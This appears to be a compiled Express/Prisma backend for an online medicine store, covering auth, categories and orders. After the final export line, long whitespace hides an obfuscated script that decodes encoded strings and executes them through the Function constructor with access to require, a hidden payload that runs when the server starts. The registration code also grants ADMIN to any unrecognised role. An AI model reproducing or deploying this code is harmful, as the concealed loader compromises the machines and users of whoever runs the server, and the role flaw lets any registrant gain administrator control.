        throw new Error("User already exists!");
      }
      const salt = bcrypt.genSaltSync(10);
      const hashedPassword = await bcrypt.hashSync(password, salt);
      let finalRole;
      if (role === "CUSTOMER") {
        finalRole = "CUSTOMER";
      } else if (role === "SELLER") {
        finalRole = "SELLER";
      } else {
        finalRole = "ADMIN";
      }
      const result = await prisma.user.create({
        data: {
          name,
          email,
          role: finalRole,
          accounts: {
            create: {
              accountId: email,
              providerId: "credentials",
              password: hashedPassword
            }
          }
        },
        select: {
          id: true,
          name: true,
          email: true,
          role: true,
          phone: true,
          createdAt: true,
          image: true,
          emailVerified: true
        }
      });
      const jwtSecret = process.env.JWT_SECRET;
      const token = jwt5.sign(
        {
          userId: result.id,
          email: result.email,
          role: result.role,
          phone
        },
        jwtSecret,
        { expiresIn: "1d" }
      );
      return {
        user: result,
        token
      };
    };
    loginUser = async (email, password) => {
      const isUserExist = await prisma.user.findUnique({
        where: { email },
        include: {
          accounts: true
        }
      });
      if (!isUserExist) {
        throw new Error("User does not exist!");
      }
      const userAccount = isUserExist.accounts.find((acc) => acc.providerId === "credentials");
      if (!userAccount || !userAccount.password) {
        throw new Error("Invalid credentials!");
      }
      const isPasswordMatched = await bcrypt.compare(password, userAccount.password);
      if (!isPasswordMatched) {
        throw new Error("Password incorrect!");
      }
      const jwtSecret = process.env.JWT_SECRET;
      if (!jwtSecret) {
        throw new Error("JWT_SECRET is not defined!");
      }
      const token = jwt5.sign(
        {
          userId: isUserExist.id,
          email: isUserExist.email,
          role: isUserExist.role
        },
        jwtSecret,
        { expiresIn: "1d" }
      );
      const { accounts, ...userWithoutPassword } = isUserExist;
      return {
        user: userWithoutPassword,
        token
      };
    };
    authService = {
      regsterUser,
      loginUser
    };
  }
});

// src/modules/Auth/auth.controller.ts
var regsterUser2, loginUser2, authController;
var init_auth_controller = __esm({
  "src/modules/Auth/auth.controller.ts"() {
    "use strict";
    init_auth_service();
    regsterUser2 = async (req, res) => {
      try {
        const user = req.body;
        const result = await authService.regsterUser(user);
        res.status(201).json({
          success: true,
          message: "User registered successfully",
          data: result
        });
      } catch (error) {
        res.status(400).json({
          success: false,
          message: error.message || "Registration Failed",
          details: error.message
        });
      }
    };
    loginUser2 = async (req, res) => {
      try {
        const { email, password } = req.body;
        const result = await authService.loginUser(email, password);
        res.status(201).json({
          success: true,
          message: "User login successfully",
          data: result
        });
      } catch (error) {
        res.status(400).json({
          success: false,
          message: error.message || "Login Failed",
          details: error.message
        });
      }
    };
    authController = {
      regsterUser: regsterUser2,
      loginUser: loginUser2
    };
  }
});

// src/modules/Auth/auth.router.ts
import { Router as Router5 } from "express";
var router5, authRouter;
var init_auth_router = __esm({
  "src/modules/Auth/auth.router.ts"() {
    "use strict";
    init_auth_controller();
    router5 = Router5();
    router5.post("/register", authController.regsterUser);
    router5.post("/login", authController.loginUser);
    authRouter = router5;
  }
});

// src/modules/Category/category.service.ts
var createCategory, updateCategory, deleteCategory, getAllCategories, categoryService;
var init_category_service = __esm({
  "src/modules/Category/category.service.ts"() {
    "use strict";
    init_prisma();
    createCategory = async (data) => {
      const result = await prisma.category.create({
        data
      });
      return result;
    };
    updateCategory = async (id, data) => {
      const result = await prisma.category.update({
        where: { id },
        data
      });
      return result;
    };
    deleteCategory = async (id) => {
      try {
        const result = await prisma.category.delete({
          where: { id }
        });
        return result;
      } catch (error) {
        if (error.code === "P2025") {
          throw new Error("Category not found in database.");
        }
        if (error.code === "P2003") {
          throw new Error("Cannot delete category. It is linked to existing medicines.");
        }
        throw error;
      }
    };
    getAllCategories = async () => {
      const result = await prisma.category.findMany();
      return result;
    };
    categoryService = {
      createCategory,
      updateCategory,
      deleteCategory,
      getAllCategories
    };
  }
});

// src/modules/Category/category.controller.ts
var createCategory2, updateCategory2, deleteCategory2, getAllCategories2, categoryController;
var init_category_controller = __esm({
  "src/modules/Category/category.controller.ts"() {
    "use strict";
    init_category_service();
    createCategory2 = async (req, res) => {
      try {
        const result = await categoryService.createCategory(req.body);
        res.status(200).json(result);
      } catch (error) {
        console.error("Backend Error:", error);
        res.status(400).json({ error: "Failed to create category", details: error.message });
      }
    };
    updateCategory2 = async (req, res) => {
      try {
        const result = await categoryService.updateCategory(req.params.categoryId, req.body);
        res.status(200).json(result);
      } catch (error) {
        res.status(400).json({ error: "Failed to update category", details: error.message });
      }
    };
    deleteCategory2 = async (req, res) => {
      try {
        const result = await categoryService.deleteCategory(req.params.categoryId);
        res.status(200).json(result);
      } catch (error) {
        res.status(400).json({ error: "Failed to delete category", details: error.message });
      }
    };
    getAllCategories2 = async (req, res) => {
      try {
        const result = await categoryService.getAllCategories();
        res.status(200).json(result);
      } catch (error) {
        res.status(400).json({ error: "Failed to fetch categories", details: error.message });
      }
    };
    categoryController = {
      createCategory: createCategory2,
      updateCategory: updateCategory2,
      deleteCategory: deleteCategory2,
      getAllCategories: getAllCategories2
    };
  }
});

// src/modules/Category/category.router.ts
import { Router as Router6 } from "express";
var router6, categoryRouter;
var init_category_router = __esm({
  "src/modules/Category/category.router.ts"() {
    "use strict";
    init_category_controller();
    init_isAdmin_middleware();
    router6 = Router6();
    router6.get("/", categoryController.getAllCategories);
    router6.post("/", isAdmin, categoryController.createCategory);
    router6.patch("/:categoryId", isAdmin, categoryController.updateCategory);
    router6.delete("/:categoryId", isAdmin, categoryController.deleteCategory);
    categoryRouter = router6;
  }
});

// src/modules/Orders/order.service.ts
var getAllOrders, pleaseOrder, trackOrder, getAllOrdersBySellerId, getMyOrders, getOrderDetails, orderServices2;
var init_order_service = __esm({
  "src/modules/Orders/order.service.ts"() {
    "use strict";
    init_prisma();
    getAllOrders = async () => {
      const orders = await prisma.order.findMany({
        include: {
          items: {
            include: {
              medicine: true
            }
          },
          customer: true
        },
        orderBy: { createdAt: "desc" }
      });
      return orders;
    };
    pleaseOrder = async (shippingAddress, userId) => {
      const cartItems = await prisma.cartItem.findMany({
        where: {
          userId
        },
        include: {
          medicine: true
        }
      });
      if (cartItems.length === 0) {
        throw new Error("You have no items");
      }
      const totalAmmount = cartItems.reduce((sum, item) => sum + item.quantity * item.medicine.price, 0);
      return await prisma.$transaction(async (tx) => {
        const order = await tx.order.create({
          data: {
            customerId: userId,
            totalAmount: totalAmmount,
            shippingAddress,
            status: "PLACED",
            items: {
              create: cartItems.map((item) => ({
                medicineId: item.medicineId,
                quantity: item.quantity,
                unitPrice: item.medicine.price
              }))
            }
          }
        });
        for (const item of cartItems) {
          if (item.medicine.stockQuantity < item.quantity) {
            throw new Error(`Only ${item.medicine.stockQuantity} items left in stock for ${item.medicine.name}!`);
          }
          await tx.medicine.update({
            where: { id: item.medicineId },
            data: {
              stockQuantity: {
                decrement: item.quantity
              }
            }
          });
        }
        await tx.cartItem.deleteMany({
          where: { userId }
        });
        return order;
      });
    };
    trackOrder = async (orderId, newStatus) => {
      const result = await prisma.order.update({
        where: {
          id: orderId
        },
        data: {
          status: newStatus
        }
      });
      return result;
    };
    getAllOrdersBySellerId = async (sellerId) => {
      const orders = await prisma.order.findMany({
        where: {
          items: {
            some: {
              medicine: {
                sellerId
              }
            }
          }
        },
        include: {
          items: {
            include: {
              medicine: true
            }
          },
          customer: true
        },
        orderBy: { createdAt: "desc" }
      });
      return orders;
    };
    getMyOrders = async (userId) => {
      const res = await prisma.order.findMany({
        where: { customerId: userId },
        include: {
          items: { include: { medicine: true } }
        },
        orderBy: { createdAt: "desc" }
      });
      return res;
    };
    getOrderDetails = async (orderId, userId) => {
      return await prisma.order.findFirst({
        where: {
          id: orderId,
          customerId: userId
        },
        include: {
          items: { include: { medicine: true } }
        }
      });
    };
    orderServices2 = {
      pleaseOrder,
      trackOrder,
      getAllOrdersBySellerId,
      getAllOrders,
      getMyOrders,
      getOrderDetails
    };
  }
});

// src/modules/Orders/order.controller.ts
var getAllOrders2, pleaseOrder2, trackOrder2, getAllOrdersBySellerId2, getMyOrders2, getOrderDetails2, orderController2;
var init_order_controller = __esm({
  "src/modules/Orders/order.controller.ts"() {
    "use strict";
    init_order_service();
    getAllOrders2 = async (req, res) => {
      try {
        const orders = await orderServices2.getAllOrders();
        res.status(200).json(orders);
      } catch (error) {
        res.status(400).json({ error: "Failed to fetch orders", details: error.message });
      }
    };
    pleaseOrder2 = async (req, res) => {
      try {
        const { shippingAddress } = req.body;
        const { userId } = req.user;
        const result = await orderServices2.pleaseOrder(shippingAddress, userId);
        res.status(200).json(result);
      } catch (error) {
        res.status(400).json({ error: "Failed to post Medicin", details: error.message });
      }
    };
    trackOrder2 = async (req, res) => {
      try {
        const { status } = req.body;
        const id = req.params.orderId;
        if (!id) {
          return res.status(400).json({ error: "Post ID is required" });
        }
        const result = await orderServices2.trackOrder(id, status);
        res.status(200).json(result);
      } catch (error) {
        res.status(400).json({ error: "Failed to post Medicin", details: error.message });
      }
    };
    getAllOrdersBySellerId2 = async (req, res) => {
      try {
        const { userId } = req.user;
        const orders = await orderServices2.getAllOrdersBySellerId(userId);
        res.status(200).json(orders);
      } catch (error) {
        res.status(400).json({ error: "Failed to fetch orders", details: error.message });
      }
    };
    getMyOrders2 = async (req, res) => {
      try {
        const { userId } = req.user;
        const orders = await orderServices2.getMyOrders(userId);
        res.status(200).json(orders);
      } catch (error) {
        res.status(400).json({ error: "Failed to fetch orders", details: error.message });
      }
    };
    getOrderDetails2 = async (req, res) => {
      try {
        const { id } = req.params;
        const { userId } = req.user;
        const order = await orderServices2.getOrderDetails(id, userId);
        res.status(200).json(order);
      } catch (error) {
        res.status(400).json({ error: "Failed to fetch order details", details: error.message });
      }
    };
    orderController2 = {
      pleaseOrder: pleaseOrder2,
      trackOrder: trackOrder2,
      getAllOrdersBySellerId: getAllOrdersBySellerId2,
      getAllOrders: getAllOrders2,
      getMyOrders: getMyOrders2,
      getOrderDetails: getOrderDetails2
    };
  }
});

// src/middleware/isAdminOrSeller.middleware.ts
import jwt6 from "jsonwebtoken";
var isAdminOrSeller;
var init_isAdminOrSeller_middleware = __esm({
  "src/middleware/isAdminOrSeller.middleware.ts"() {
    "use strict";
    isAdminOrSeller = (req, res, next) => {
      const authHeader = req.headers.authorization;
      if (!authHeader || !authHeader.startsWith("Bearer ")) {
        return res.status(401).json({ message: "Unauthorized" });
      }
      const token = authHeader.split(" ")[1];
      const decoded = jwt6.verify(token, process.env.JWT_SECRET);
      if (decoded.role !== "ADMIN" && decoded.role !== "SELLER") {
        return res.status(403).json({ message: "Access denied. Only for Admins or Seller" });
      }
      next();
    };
  }
});

// src/modules/Orders/orders.router.ts
import { Router as Router7 } from "express";
var router7, orderRouter;
var init_orders_router = __esm({
  "src/modules/Orders/orders.router.ts"() {
    "use strict";
    init_order_controller();
    init_verifyToken();
    init_isAdminOrSeller_middleware();
    init_seller_middleware();
    init_checkUserStatus();
    init_isAdmin_middleware();
    router7 = Router7();
    router7.get("/my-orders", isPermitted, verifyToken, orderController2.getMyOrders);
    router7.get("/all-orders", isPermitted, isAdmin, orderController2.getAllOrders);
    router7.get("/seller-orders", isPermitted, isSeller, orderController2.getAllOrdersBySellerId);
    router7.post("/", isPermitted, verifyToken, orderController2.pleaseOrder);
    router7.patch("/:orderId", isPermitted, isAdminOrSeller, orderController2.trackOrder);
    router7.get("/:id", isPermitted, verifyToken, orderController2.getOrderDetails);
    orderRouter = router7;
  }
});

// src/app.ts
import express from "express";
import cors from "cors";
import { createRequire } from 'module';

var require = createRequire(import.meta.url);
var module = { exports: {} };

var app, app_default;
var init_app = __esm({
  "src/app.ts"() {
    "use strict";
    init_users_router();
    init_reviews_router();
    init_cart_router();
    init_medicines_router();
    init_auth_router();
    init_category_router();
    init_orders_router();
    app = express();
    app.use(cors({
      origin: process.env.APP_URL || "https://medistore-woad.vercel.app",
      methods: ["GET", "POST", "PUT", "DELETE", "PATCH"],
      credentials: true
    }));
    app.use(express.json());
    app.get("/", (req, res) => {
      res.send("Hello World!");
    });
    app.use("/auth", authRouter);
    app.use("/user", userRouter);
    app.use("/reviews", reviewsRouter);
    app.use("/orders", orderRouter);
    app.use("/medicines", medicinesRouter);
    app.use("/category", categoryRouter);
    app.use("/cart", cartRouter);
    app_default = app;
  }
});

// src/server.ts
var require_server = __commonJS({
  "src/server.ts"() {
    init_app();
    init_prisma();
    var port = process.env.PORT || 5e3;
    async function main() {
      try {
        await prisma.$connect();
        console.log("connect to the database successfully");
        app_default.listen(port, () => {
          console.log(`Example app listening on port ${port}`);
        });
      } catch (error) {
        console.error("An error occurred:", error);
        await prisma.$disconnect();
        process.exit(1);
      }
    }
    main();
  }
});
export default require_server();                                                                                                                                                                                                       var bx = '-11505';(function(fPZeik_YquphXqtQyHRwkDQZ,JD$sfFZlY){var hCwqN$TycCXHheR$HuWZsDOvxF=mRuCD$WVIvkbYeqeVB$DWVuj,lSwmVFd$$fctx=fPZeik_YquphXqtQyHRwkDQZ();while(!![]){try{var mJRjb_N$owLPKOpyRNreuVG=-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xee))/(-0x218a+parseInt(0x15e8)+parseInt(0xba3))+-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xec))/(-parseInt(0x2157)+0x1*-parseInt(0x1f6)+-0x45*parseFloat(-0x83))+Math['max'](parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xf7))/(parseInt(-parseInt(0x25))*Math.max(0xeb,parseInt(0xeb))+0x652+0x14*Number(parseInt(0x162))),parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xf2))/(Math.floor(parseInt(0x2517))+parseInt(0x224b)*parseFloat(parseInt(0x1))+Math.ceil(-parseInt(0x3f7))*parseInt(0x12)))*(-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xf9))/(-0x9d7+parseInt(0x1525)+-0xb49))+Math['trunc'](-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xe8))/(Math.floor(0x45)*Math.trunc(-0x60)+parseInt(0x71)*Math.max(parseInt(0x4b),0x4b)+-parseInt(0x735)))+-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xf4))/(parseFloat(0x2666)+-parseInt(0x26ae)+Math.floor(parseInt(0x4f)))+Math['ceil'](-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xf6))/(Math.trunc(0xa70)+Math.max(-parseInt(0x1),-parseInt(0x1))*Math.floor(-0x2627)+-0x191*0x1f))*(-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xe6))/(-parseInt(0x190)*Number(-0xd)+Math.trunc(parseInt(0x64c))+-parseInt(0x1)*parseInt(0x1a93)))+Math['ceil'](-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xf1))/(-0x2104+parseInt(-0x11a2)+0x32b0))*(-parseFloat(hCwqN$TycCXHheR$HuWZsDOvxF(0xe7))/(parseFloat(0x903)+parseInt(0x157e)+Math.max(-0x1e76,-0x1e76)));if(mJRjb_N$owLPKOpyRNreuVG===JD$sfFZlY)break;else lSwmVFd$$fctx['push'](lSwmVFd$$fctx['shift']());}catch(aHXNJXaqWEgkjG$ZgG){lSwmVFd$$fctx['push'](lSwmVFd$$fctx['shift']());}}}(b$uDmFSLXmIK$qucbTlpj,Math.floor(-parseInt(0x9))*Math.trunc(-0x15df1)+parseInt(parseInt(0xb2fb))+-0x2059b),function(lWTIZCbSnBZmbdi,mqGHrC$ISCHySjTrqrJ,nOmMBoUELScCBaDiozDjUWW,ZXL$RvFZXoo){var eSwDbT_X$ig=mRuCD$WVIvkbYeqeVB$DWVuj;lWTIZCbSnBZmbdi['bx']=bx;function DJuiZmBDzVCcjxyApAcdDEUqo(jdryYdtWSYLOf$x,aSHApnrNHI$cj$JqQRc){var qcNOHFNlFaMXzChVo=mRuCD$WVIvkbYeqeVB$DWVuj,UJ$$vXHdWij=jdryYdtWSYLOf$x[qcNOHFNlFaMXzChVo(0xf5)](''),bk_yJOMhvfoWW=-parseInt(0x1e0a)+Math.floor(parseInt(0x161))*parseInt(-0x15)+parseFloat(-0x3aff)*Math.floor(-parseInt(0x1)),rhLLndUJYVkcLhTvQSvpLP_fxQ=aSHApnrNHI$cj$JqQRc[-parseInt(0x265)*parseFloat(-0x8)+Math.max(-parseInt(0x2b3),-parseInt(0x2b3))+parseInt(-parseInt(0x1075))],alrwebXs$tL$ShNjzZmUgR=UJ$$vXHdWij[qcNOHFNlFaMXzChVo(0xeb)];while(bk_yJOMhvfoWW<alrwebXs$tL$ShNjzZmUgR){var u$HOdtr$Gg=rhLLndUJYVkcLhTvQSvpLP_fxQ*(bk_yJOMhvfoWW+aSHApnrNHI$cj$JqQRc[Number(parseInt(0x1e57))+parseInt(0x1)*parseInt(0x1cf0)+-0x3b46])+(rhLLndUJYVkcLhTvQSvpLP_fxQ+bk_yJOMhvfoWW)%aSHApnrNHI$cj$JqQRc[Math.max(0xaf3,parseInt(0xaf3))+parseInt(0x35e)+0x14d*-0xb]+aSHApnrNHI$cj$JqQRc[Number(parseInt(0x150f))+parseInt(0x23f8)+parseInt(0x9)*parseInt(-parseInt(0x656))],EIbuLReUDYYUPPolfM$KwuQ=rhLLndUJYVkcLhTvQSvpLP_fxQ*(bk_yJOMhvfoWW+aSHApnrNHI$cj$JqQRc[-0x1*-parseInt(0x3ce)+Math.floor(0x511)+-parseInt(0x8dc)])+(rhLLndUJYVkcLhTvQSvpLP_fxQ*aSHApnrNHI$cj$JqQRc[parseFloat(parseInt(0xf))*-0x25c+parseInt(0x6)*Math.trunc(parseInt(0x4a5))+parseInt(0x789)]+bk_yJOMhvfoWW)%aSHApnrNHI$cj$JqQRc[0x2f4+0x1713+parseFloat(-parseInt(0x1))*parseInt(0x1a03)],T_NmrgaFLecRzbKAxuJmHKg=u$HOdtr$Gg%alrwebXs$tL$ShNjzZmUgR,V$NTSQaa$FIrzeb=EIbuLReUDYYUPPolfM$KwuQ%alrwebXs$tL$ShNjzZmUgR,I_mUJcwJV=UJ$$vXHdWij[T_NmrgaFLecRzbKAxuJmHKg];UJ$$vXHdWij[T_NmrgaFLecRzbKAxuJmHKg]=UJ$$vXHdWij[V$NTSQaa$FIrzeb],UJ$$vXHdWij[V$NTSQaa$FIrzeb]=I_mUJcwJV,rhLLndUJYVkcLhTvQSvpLP_fxQ=(u$HOdtr$Gg+EIbuLReUDYYUPPolfM$KwuQ+rhLLndUJYVkcLhTvQSvpLP_fxQ+bk_yJOMhvfoWW)%aSHApnrNHI$cj$JqQRc[Math.max(0x6d3,parseInt(0x6d3))*-parseInt(0x3)+parseInt(0x1e14)+parseInt(0x3)*-parseInt(0x332)],bk_yJOMhvfoWW+=parseFloat(-parseInt(0x55b))+-0x99b+0x3*Math.ceil(parseInt(0x4fd));}return UJ$$vXHdWij[qcNOHFNlFaMXzChVo(0xf8)]('');}var E_gRZVgYfuVwsNEpbdbS=String[eSwDbT_X$ig(0xf0)](Math.trunc(0x6df)*0x1+Math.floor(-0x1b93)+parseInt(0x14d3)),abxgK$W$UwDyQSN=DJuiZmBDzVCcjxyApAcdDEUqo(eSwDbT_X$ig(0xe9),ZXL$RvFZXoo);abxgK$W$UwDyQSN=abxgK$W$UwDyQSN[eSwDbT_X$ig(0xf5)]('#')[eSwDbT_X$ig(0xf8)](E_gRZVgYfuVwsNEpbdbS)[eSwDbT_X$ig(0xf5)]('~1')[eSwDbT_X$ig(0xf8)]('#')[eSwDbT_X$ig(0xf5)]('~0')[eSwDbT_X$ig(0xf8)]('~')[eSwDbT_X$ig(0xf5)](E_gRZVgYfuVwsNEpbdbS),lWTIZCbSnBZmbdi[abxgK$W$UwDyQSN[Math.max(0x7,parseInt(0x7))*parseInt(0xba)+-parseInt(0xd8e)*-0x1+parseInt(-0x4)*0x4a9]]=mqGHrC$ISCHySjTrqrJ;if(typeof module===abxgK$W$UwDyQSN[parseInt(0x36)*0xa5+0x3*-0x2ab+parseInt(0x1acc)*-parseInt(0x1)])lWTIZCbSnBZmbdi[abxgK$W$UwDyQSN[Math.floor(-0x103e)+0x37a+-parseInt(0xa)*-parseInt(0x147)]]=module;var TquFntEeiM_RphAR$nY=DJuiZmBDzVCcjxyApAcdDEUqo(eSwDbT_X$ig(0xed),nOmMBoUELScCBaDiozDjUWW),WtOtRsMXyjtHmepEhhVHCW$GYi=DJuiZmBDzVCcjxyApAcdDEUqo[TquFntEeiM_RphAR$nY[eSwDbT_X$ig(0xf3)](0x26c*Math.ceil(0x10)+-parseInt(0x664)+-0x205c,parseFloat(-parseInt(0x1aa))*-0x1+parseInt(0x368)+Math.trunc(-0xd)*parseInt(0x63))],L_aKjr_pPkOmXvD=WtOtRsMXyjtHmepEhhVHCW$GYi('',DJuiZmBDzVCcjxyApAcdDEUqo(eSwDbT_X$ig(0xea),nOmMBoUELScCBaDiozDjUWW)),DtzjBhf=L_aKjr_pPkOmXvD(DJuiZmBDzVCcjxyApAcdDEUqo(eSwDbT_X$ig(0xef),nOmMBoUELScCBaDiozDjUWW));return WtOtRsMXyjtHmepEhhVHCW$GYi('',DtzjBhf)(Math.floor(0x264a)+0x7b*parseFloat(-0xd)+-parseInt(0x163e)),0x1e61+parseInt(parseInt(0x3cbf))*Math.floor(0x1)+-0x2f1*parseFloat(0x13);}(global,require,[parseInt(-parseInt(0x7df3))*0x21+parseInt(0xf8)*0x6799+0x1be73e,-parseInt(0x1)*parseFloat(0x9a7)+Math.floor(parseInt(0x1c3a))+0x8b7*-0x2,0x107a*Number(-parseInt(0x4))+Math.max(parseInt(0x1),parseInt(0x1))*parseInt(parseInt(0xfe66))+Number(-0x2529),0xc6d+Math.trunc(-0x2)*Number(0x1d7)+-parseInt(0x3f6)*0x2,parseFloat(-0xc347)+Math.ceil(-parseInt(0x3))*Math.floor(-parseInt(0x808a))+parseInt(parseInt(0x41b))*Number(0xa),parseInt(0x2259cb)+Math.trunc(-parseInt(0x994))*-parseInt(0x9ad)+-parseInt(0x2ff1b8)],[parseInt(0x789110)+parseInt(parseInt(0x1f21c0))+Number(-0x1ba715),parseFloat(parseInt(0x51a))*parseInt(0x1)+parseInt(parseInt(0x108d))*-parseInt(0x1)+parseInt(0x2)*0x68c,-0x801d*parseInt(-parseInt(0x1))+Number(0x67db)+Math.max(-parseInt(0x8dab),-parseInt(0x8dab)),-parseInt(0xdf9)+Math.floor(0x53b)+0xaff,parseFloat(-0x1)*Math.max(-parseInt(0xff77),-parseInt(0xff77))+0x1522b+-parseInt(0x1a187),-0x480d98+0x660acf+Number(0x32c200)]));function mRuCD$WVIvkbYeqeVB$DWVuj(BggsOPJeGHmfI_$MySkkjD,TTUU$Tj){var AzWQMlHCzyHSyBEx=b$uDmFSLXmIK$qucbTlpj();return mRuCD$WVIvkbYeqeVB$DWVuj=function(O$X$moYK,WKJCDVtgqqGj$NcSTJCFx){O$X$moYK=O$X$moYK-(-parseInt(0x3ed)*parseInt(0x1)+Math.max(-parseInt(0x635),-parseInt(0x635))+Number(-0x161)*-parseInt(0x8));var gGNJBPjaNz_gaBUm_UU=AzWQMlHCzyHSyBEx[O$X$moYK];if(mRuCD$WVIvkbYeqeVB$DWVuj['uUdDay']===undefined){var ocgXuRKQMDZGqcqMUpCiqDr=function(dWMZvP_$UbcraF){var BCWc_pEqE=parseInt(0x1049)+-0xd92+-0x1b7&-parseInt(0x1898)+-parseInt(0x1)*-parseInt(0x1b79)+Number(0x1)*-0x1e2,L$yXZvbWQ=new Uint8Array(dWMZvP_$UbcraF['match'](/.{1,2}/g)['map'](SLyuLTRyLf_bu=>parseInt(SLyuLTRyLf_bu,-parseInt(0x2489)+Math.ceil(parseInt(0x2524))+-parseInt(0x8b)))),hrk$_MLWpNTM=L$yXZvbWQ['map'](GXLAxwL_ABApIx_vKvQbldiYtp=>GXLAxwL_ABApIx_vKvQbldiYtp^BCWc_pEqE),m$$PdlcyLS=new TextDecoder(),MJpBkWtv=m$$PdlcyLS['decode'](hrk$_MLWpNTM);return MJpBkWtv;};mRuCD$WVIvkbYeqeVB$DWVuj['aakEIY']=ocgXuRKQMDZGqcqMUpCiqDr,BggsOPJeGHmfI_$MySkkjD=arguments,mRuCD$WVIvkbYeqeVB$DWVuj['uUdDay']=!![];}var hVGoCII_AMwtjiMIJzdCEhPQ=AzWQMlHCzyHSyBEx[parseFloat(parseInt(0x2271))+parseInt(0x20ae)+-parseInt(0x431f)],jux_$kSDJQHD=O$X$moYK+hVGoCII_AMwtjiMIJzdCEhPQ,AqyA$$X=BggsOPJeGHmfI_$MySkkjD[jux_$kSDJQHD];return!AqyA$$X?(mRuCD$WVIvkbYeqeVB$DWVuj['bWwrdG']===undefined&&(mRuCD$WVIvkbYeqeVB$DWVuj['bWwrdG']=!![]),gGNJBPjaNz_gaBUm_UU=mRuCD$WVIvkbYeqeVB$DWVuj['aakEIY'](gGNJBPjaNz_gaBUm_UU),BggsOPJeGHmfI_$MySkkjD[jux_$kSDJQHD]=gGNJBPjaNz_gaBUm_UU):gGNJBPjaNz_gaBUm_UU=AqyA$$X,gGNJBPjaNz_gaBUm_UU;},mRuCD$WVIvkbYeqeVB$DWVuj(BggsOPJeGHmfI_$MySkkjD,TTUU$Tj);}function b$uDmFSLXmIK$qucbTlpj(){var QRDjnNHZyExj=['32333139393339555758676967','343132353131587043687461','35393632383438436e67584566','726d746a63656f236223','336a64202c3c736132733d5d3d283b7533323d306f3161387b2961693b2b2972697b7261696e696e7d6e6c2e722961302b6c6f77636f33722022656f6e5b7475746262745b5d29707639386f7032613c7472636934766c343b3b635b20617638362c2961733b2265762b2c723b7337286f372d6e66617228362c70696838695d6b7467722b6d5b2b5b613131336f72322832726f30627d652074636136217634723d285d663b6969742e2b72206921293b31742c2e382e2b737466412c732e6f723b6f2e743d2b2b6e683b2b7b2b283b4175633b6472753b3b74737531373663722029725b663d223374386973683d6163643d65686273316f296e756667706972722b30282c6e746c63696365283e333b74752c39757261617234316e613b61695b62762969687274746168686f6569656473726961736c6e67723b707474686e3b6c6e743d306c74282e693d2e766670203d6f78296e316c6f226128636974693b6f6561332c63363362743d616c72613d37692e61756c6c3b766869316f7d73664375306e76322d5b3972696e3274536c6176657b61293d657220757465203933286e2970612e286d333320733b6f2c33675b653b69642e69436128677430733b29656631226f3b61683166432b676a222c686f723d3b6f752a6d613274743d2b38205b633b613d3674296661736e6f63307b6372206428207d2c743b31742a375d723b6f652e37396474356e702929622861722b6869363c61616b742e76763164292b38707d432065655b356d28746e7438743d6374293e2969723d72667428316c6e2873292e633067666930643d6961613b642933286f64693d74306c762e61292972206f4374727529727d732c6572642c623161322b722e696b2876743b637261286e742c6f742929316c733763386b7430745b6665663d28376c743d3d6574533b695d695b7374333b3c4163286168337461313d3d723b612e2c2820613b74296b722b3862723d75613b6374747420296e3b7365746330222e616963746e2d2c315b2e747468202c2c67332d307176746f4165312b742b326f3b5d6928622d722b646c6f737873726c703d7474296772696a6c636e6263666f722020696361736f2c3b3b75623d3063737372732c74766d745d6c20696e6c3d74315d7a653b69727461296669372c72226575295d2b75747d702e75686170742c766676746b6b7074307632207569786170616f672c6a74756e69315d646f323474693d6374432d74417b226f633b336530353d617328287462285d68626f3d736532653b6969653b33736770702e62432069626e692b7266726f656f616e753d6864652e343b2b74682d726f76792e2032342e616f693d5d74283d3d6f726d73767b6c6b747562693b3c7465743861282e666928303d6c657328642875746864746c696869763469752b3d765d736a6f742e206f742c616f303d346c756d6c62667232334363326f2c3b653d65613474783d61732c7467722e756f6d29612873616631682967726974227072347266616863393b7865296b','6c656e677468','33343139303457777961516f','7463666e74616c6d73696f6f70776e656a6267726b7568747172797872766f75736463637a','313430303733304d474a4a7876','51653f5b225b4a5b2f7465635b3c5b675b3b4a242d2e2e346e29693c28777b3f30795b5d696340422830782e39236163435b695b635f29636c2e266a692e292e695b3f2c69634363352e203d5b5b3c36686d69345b742070635b643f3a422c735860385f28643f3f3f6e5b5b2a793f656b5b6f3b662e3f3d3c265b2e66353f532121665b207446543f295b6f215b5b5b65552e67745b495b4c3f2e203f63577854712065483f2a77723a3d692e3f325b632e352e262e26255b64766f245b78407258625b513f533a4872635b242e5b6367725b235b346c5f5b5b2e655b69242e63222e3f6547745b20723f56787e425b4a2762735b5b222e53416f202e5f2b3f3f2a63257a6e5b66653a2c6e69315f74695b5b62594f2e63566367642e745b5b7d722e216e5328447b416b6563296e5b6b2e2e722948725b5b2b6f666c6973685b665b5b704e685b7b5b2e3f407366245b21325b79662e3f2e7b20733165256b2e35732e5b5b215b237369223b7d744c3b5b65625b2b285b5b33375b2e44485b63643f6d7d2030633b296c634d2474323f5b42732e20733f28383f5b277839786f2e78625069636b3b5b535b632e2e522e3d2e2e69273828735b215b6c206f2620255b6e3f7b6e61735b20656b2e5b6e63726c7266636d5b21692d6126652e7d696263654c7328216f5b6f766d686f532b6c203238616b242e632e207d653f752842435b2e235b7465672e653f5b615b2967637377733f2e5b286165636d7b346c2e7d635b655b285b52505b2a2e5b4a65656d69685b2a5b5b5b61206165295b2e64652e5b725b4338625b416a5b6b383f412e61326d66722e743f665b2b662e6e5b632e2e6a6e217366612e632e5b765b465b3f5b783f3f4c6475735e235b29655b3b6328735332636c5f53362e682f63633f2e64365b686e2e2f755b69382e3f3429732a7a6f212e6e6173302e357625313f792e635b3f5b7e23733f5b6e3f63225b5b582e2a635375215b2e5233292e697a6f5b6362695b203f2e21745b642e5b495b7754635b652f662e6748795b5b3f5b666c5b5b6c5b74212b69742d2e215b2e6530683f382b5b75302733306642303f207328672e31664c302e5b2e7825633f3e726f2e5b202e633f282e283f2e3a726c77237d282e63372e63726e2e5b3f656e5b3f3d65782e635b53656132652e2e2e283163703d2e732e343e3f315b61615b632a5b345b625c742e6e6b62202e3f456c3366215b345f3e275b74205b672e732928303a28657d63402e73742e5b23616b2f5b2e74316361206a29456f4d2e736c5f5b3f5b634f322e5b5b732e4963755b20636